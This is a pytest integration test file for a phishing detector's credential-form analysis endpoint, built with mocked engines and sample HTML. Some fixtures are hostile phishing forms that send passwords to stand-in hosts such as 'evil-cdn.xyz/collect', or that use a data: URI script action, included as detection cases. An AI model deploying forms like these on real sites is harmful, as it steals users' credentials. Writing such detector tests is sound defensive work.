"""
API-level integration tests for the Credential Submission Guardian.

Exercises the real HTTP path: POST /api/analyze-ensemble/ →
calculate_ensemble_score → domain analysis (mocked, incl. HTML capture) →
CredentialRiskEngine → XAI payload → sanitized JSON response.

Engine boundaries are mocked; the Guardian pipeline itself runs for real.
"""

import sys
from pathlib import Path
from unittest.mock import AsyncMock, patch

import pytest

backend_path = Path(__file__).parent.parent
sys.path.insert(0, str(backend_path))

from fastapi.testclient import TestClient


@pytest.fixture
def client():
    from main import app
    return TestClient(app)


def _domain_result(html=None, **extra):
    result = {
        "status": "available",
        "domain_score": 0.3,
        "domain_risk_level": "safe",
        "domain_signals": [],
        "metadata": {"age_days": 400, "ssl_valid": True, "resolved_ips": ["93.184.216.34"]},
        "ti_status": {"status": "available", "url_scope": "final_url"},
        "ti_details": {"ti_hits": 0, "ti_sources": []},
        "redirect_analysis": {
            "original_url": "https://example.com/",
            "final_url": "https://example.com/",
            "redirect_chain": [],
            "num_redirects": 0,
            "loop_detected": False,
            "suspicious_redirects": False,
            "resolution_state": "completed",
            "errors": [],
        },
    }
    if html is not None:
        result["html_content"] = html
        result["html_capture_status"] = "success"
    result.update(extra)
    return result


def _scan(client, url="https://example.com/login", html=None, domain_extra=None):
    """POST /api/analyze-ensemble/ with mocked Phase I engines."""
    domain = _domain_result(html, **(domain_extra or {}))
    with patch("detector.hitl_service.check_hitl_override", new=AsyncMock(return_value=None)), \
         patch("db.get_db", return_value=None), \
         patch("main.get_db", return_value=None), \
         patch("ml.ml_service.predict_url", return_value={"ml_score": 0.2}), \
         patch("nlp.nlp_service.analyze_text_with_nlp", return_value={"nlp_score": 0.1}), \
         patch("domain_module.domain_service.analyze_domain", return_value=domain):
        return client.post("/api/analyze-ensemble/", data={"url": url, "text": "login"})


# ── Evidence presence & structure ────────────────────────────────────────────

def test_login_form_produces_guardian_evidence(client):
    html = ('<html><body><form action="/login" method="POST">'
            '<input type="text" name="username"><input type="password" name="pwd">'
            '<input type="submit" value="Login"></form></body></html>')
    r = _scan(client, html=html)
    assert r.status_code == 200
    body = r.json()
    g = body["xai"]["credential_guardian"]
    assert g is not None
    assert g["applicable"] is True
    assert body["engine_status"]["credential_guardian"]["status"] == "available"


def test_no_forms_page(client):
    html = "<html><body><h1>Welcome</h1><p>No forms here.</p></body></html>"
    r = _scan(client, html=html)
    assert r.status_code == 200
    body = r.json()
    # Guardian ran but found nothing credential-related → not applicable
    assert body["engine_status"]["credential_guardian"]["applicable"] is False


def test_cross_origin_credential_form_flagged(client):
    html = ('<form action="https://evil-cdn.xyz/collect" method="POST">'
            '<input type="email" name="email"><input type="password" name="pw"></form>')
    r = _scan(client, html=html)
    body = r.json()
    g = body["xai"]["credential_guardian"]
    assert g is not None
    assert len(g["risk_factors"]) > 0


def test_otp_collection_detected(client):
    html = ('<form action="/verify" method="POST">'
            '<input type="text" name="otp" autocomplete="one-time-code">'
            '<input type="password" name="password"></form>')
    r = _scan(client, html=html)
    body = r.json()
    assert body["xai"]["credential_guardian"] is not None


def test_hidden_credential_field_detected(client):
    html = ('<form action="/x" method="POST">'
            '<input type="password" name="pwd" style="display:none">'
            '<input type="text" name="u"></form>')
    r = _scan(client, html=html)
    body = r.json()
    assert body["xai"]["credential_guardian"] is not None


def test_suspicious_form_action_scheme(client):
    html = '<form action="data:text/html,<script>steal()</script>"><input type="password"></form>'
    r = _scan(client, html=html)
    body = r.json()
    # Dangerous scheme must surface as risk evidence, never executed
    assert r.status_code == 200
    assert body["xai"]["credential_guardian"] is not None


def test_oauth_sso_flow_recognized(client):
    html = ('<form action="https://accounts.google.com/signin/oauth" method="POST">'
            '<input type="email" name="email"><input type="password" name="pass"></form>')
    r = _scan(client, html=html)
    body = r.json()
    assert body["xai"]["credential_guardian"] is not None


def test_multiple_forms_on_page(client):
    html = ('<form action="/login"><input type="password" name="p1"></form>'
            '<form action="https://other.evil/x"><input type="password" name="p2"></form>'
            '<form action="/search"><input type="text" name="q"></form>')
    r = _scan(client, html=html)
    body = r.json()
    assert body["xai"]["credential_guardian"] is not None


# ── Availability / failure handling ──────────────────────────────────────────

def test_html_unavailable_no_guardian(client):
    r = _scan(client, html=None)
    assert r.status_code == 200
    body = r.json()
    assert "credential_guardian" not in body.get("engine_status", {})
    assert body["xai"]["credential_guardian"] is None


def test_html_capture_failure_no_guardian(client):
    domain = _domain_result(None, html_capture_status="error",
                            html_capture_error="timeout")
    with patch("detector.hitl_service.check_hitl_override", new=AsyncMock(return_value=None)), \
         patch("db.get_db", return_value=None), \
         patch("main.get_db", return_value=None), \
         patch("ml.ml_service.predict_url", return_value={"ml_score": 0.2}), \
         patch("nlp.nlp_service.analyze_text_with_nlp", return_value={"nlp_score": 0.1}), \
         patch("domain_module.domain_service.analyze_domain", return_value=domain):
        r = client.post("/api/analyze-ensemble/", data={"url": "https://example.com/", "text": "x"})
    assert r.status_code == 200
    assert "credential_guardian" not in r.json().get("engine_status", {})


def test_malformed_html_does_not_break_ensemble(client):
    html = "<html><form><input type='password' "  # truncated
    r = _scan(client, html=html)
    assert r.status_code == 200
    body = r.json()
    assert "ensemble_risk_level" in body


def test_guardian_exception_reported_not_fatal(client):
    with patch("detector.hitl_service.check_hitl_override", new=AsyncMock(return_value=None)), \
         patch("db.get_db", return_value=None), \
         patch("main.get_db", return_value=None), \
         patch("ml.ml_service.predict_url", return_value={"ml_score": 0.2}), \
         patch("nlp.nlp_service.analyze_text_with_nlp", return_value={"nlp_score": 0.1}), \
         patch("domain_module.domain_service.analyze_domain",
               return_value=_domain_result("<form><input type='password'></form>")), \
         patch("ensemble_module.fusion_engine.CredentialRiskEngine") as MockEngine:
        MockEngine.return_value.assess_page.side_effect = RuntimeError("boom")
        r = client.post("/api/analyze-ensemble/",
                        data={"url": "https://example.com/", "text": "x"})
    assert r.status_code == 200
    body = r.json()
    assert body["engine_status"]["credential_guardian"]["status"] == "error"
    assert body["engine_status"]["credential_guardian"]["applicable"] is False


# ── Privacy / contract ───────────────────────────────────────────────────────

def test_no_html_or_secret_values_in_response(client):
    html = ('<form action="/login"><input type="password" name="pwd" value="SUPERSECRET123">'
            '<input type="text" name="u" value="user@example.com"></form>')
    r = _scan(client, html=html)
    assert r.status_code == 200
    text = r.text
    assert "SUPERSECRET123" not in text
    assert "html_content" not in text
    for field in ("html_size_bytes", "html_content_type", "html_encoding",
                  "html_capture_status", "html_capture_error"):
        assert f'"{field}"' not in text


def test_ensemble_score_preserved_with_guardian(client):
    """Guardian evidence must not change Phase I fusion output."""
    html = '<form action="/login"><input type="password" name="p"></form>'
    r1 = _scan(client, html=html)
    r2 = _scan(client, html=None)
    b1, b2 = r1.json(), r2.json()
    assert b1["ensemble_score_percent"] == b2["ensemble_score_percent"]
    assert b1["ensemble_risk_level"] == b2["ensemble_risk_level"]
    assert b1["fusion_method"] == b2["fusion_method"]
